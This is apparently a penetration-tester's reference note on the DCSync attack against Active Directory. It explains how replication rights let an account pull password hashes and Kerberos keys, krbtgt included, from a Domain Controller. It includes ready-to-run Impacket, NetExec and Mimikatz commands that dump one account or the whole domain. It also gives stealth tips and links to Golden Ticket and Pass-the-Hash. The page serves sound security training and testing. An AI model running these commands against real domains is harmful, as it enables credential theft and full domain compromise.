---
title: "DCSync"
description: "Replicating secrets straight out of a Domain Controller — pull any account's hash, krbtgt included, without running code on the DC."
category_label: "Technique"
---

**DCSync** abuses the Directory Replication Service: a principal with replication
rights can ask a Domain Controller to **replicate account secrets**, returning the
NT hash (and Kerberos keys) of any account — up to and including `krbtgt` and the
built-in `Administrator` — **without running any code on the DC**. For authorized
testing only.

## How it works

Domain Controllers sync their databases over MS-DRSR (`DRSUAPI`). The
`IDL_DRSGetNCChanges` call returns account secrets to any caller that holds the
**DS-Replication-Get-Changes** and **DS-Replication-Get-Changes-All** extended
rights. Domain Admins have them by default; they're also frequently delegated —
or grantable if you have `WriteDacl` on the domain root.

## Requirements

- An account with replication rights over the domain (DA, or delegated — see the
  `WriteDacl` → `dacledit` step in the
  [AD Attack Primitives Cheatsheet]({{ '/notes/ad-attack-primitives/' | relative_url }})).

## Dump it

```bash
# Impacket — one user (grab krbtgt for a Golden Ticket)
impacket-secretsdump -just-dc-user krbtgt <DOMAIN>/<u>:<p>@<dc>
# Impacket — the whole domain
impacket-secretsdump -just-dc <DOMAIN>/<u>:<p>@<dc>
# NetExec
nxc smb <dc> -u <u> -p <p> --ntds
```

```txt
# Windows — Mimikatz
lsadump::dcsync /domain:<DOMAIN> /user:krbtgt
```

## Tips

- This is how you harvest the **krbtgt** key for a
  [Golden Ticket]({{ '/notes/golden-ticket/' | relative_url }}), and any admin hash
  for [Pass-the-Hash]({{ '/notes/pass-the-hash/' | relative_url }}).
- `-just-dc-user <name>` is quiet and surgical; dumping the whole domain is loud.
- No binary runs on the DC, so host-based EDR there won't see it — but replication
  from a non-DC source is a strong detection signal.
